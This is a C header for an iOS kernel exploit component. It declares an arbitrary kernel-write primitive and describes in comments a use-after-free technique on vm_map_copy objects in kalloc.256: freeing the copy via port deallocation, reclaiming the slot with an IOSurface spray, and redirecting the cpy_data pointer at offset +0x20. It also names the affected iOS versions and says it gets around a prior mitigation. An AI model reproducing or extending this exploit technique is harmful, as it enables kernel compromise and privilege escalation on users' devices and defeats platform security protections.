// vmcopy_kwrite.h — vm_map_copy.cpy_data kwrite primitive
// Alternative kwrite path that bypasses the IGMP v3 blocker.
// PAC-free, lives in kalloc.256, no zone-isolation barrier.
//
// Mechanism:
//   1. Send a large OOL Mach message → kernel allocates vm_map_copy in kalloc.256
//   2. Free the copy object via port dealloc before receive
//   3. Reclaim the freed slot with a controlled spray (IOSurface properties)
//   4. Manipulate cpy_data pointer to point at target kernel address
//   5. Receive the message → kernel copies our controlled data to target
//
// cpy_data at +0x20 in the vm_map_copy struct, PAC-free on all tested builds.
// kalloc.256 is not zone-isolated for vm_map_copy on iOS 27.0–27.3.

#ifndef vmcopy_kwrite_h
#define vmcopy_kwrite_h

#include <stdint.h>
#include <stdbool.h>

typedef struct {
    bool     success;
    uint64_t target_addr;
    uint64_t written_value;
    int      stage;         // 0=init, 1=alloc, 2=free, 3=reclaim, 4=write, 5=done
    char     error[256];
} vmcopy_kwrite_result_t;

typedef void (*vmcopy_kwrite_logfn_t)(const char *line);

/// Initialize the kwrite primitive. Must be called before write operations.
/// Requires kread to already be available (for validating the write target).
/// Returns true if initialization succeeded.
bool vmcopy_kwrite_init(void);

/// Write a 64-bit value to an arbitrary kernel address.
/// The address must be in the kernel heap (not KTRR-protected text).
/// Returns a result struct with success/failure details.
vmcopy_kwrite_result_t vmcopy_kwrite64(uint64_t addr, uint64_t value);

/// Write a 32-bit value to an arbitrary kernel address.
vmcopy_kwrite_result_t vmcopy_kwrite32(uint64_t addr, uint32_t value);

/// Clean up kwrite state and release held ports/surfaces.
void vmcopy_kwrite_destroy(void);

/// Set logging callback for detailed trace output.
void vmcopy_kwrite_set_logfn(vmcopy_kwrite_logfn_t fn);

#endif
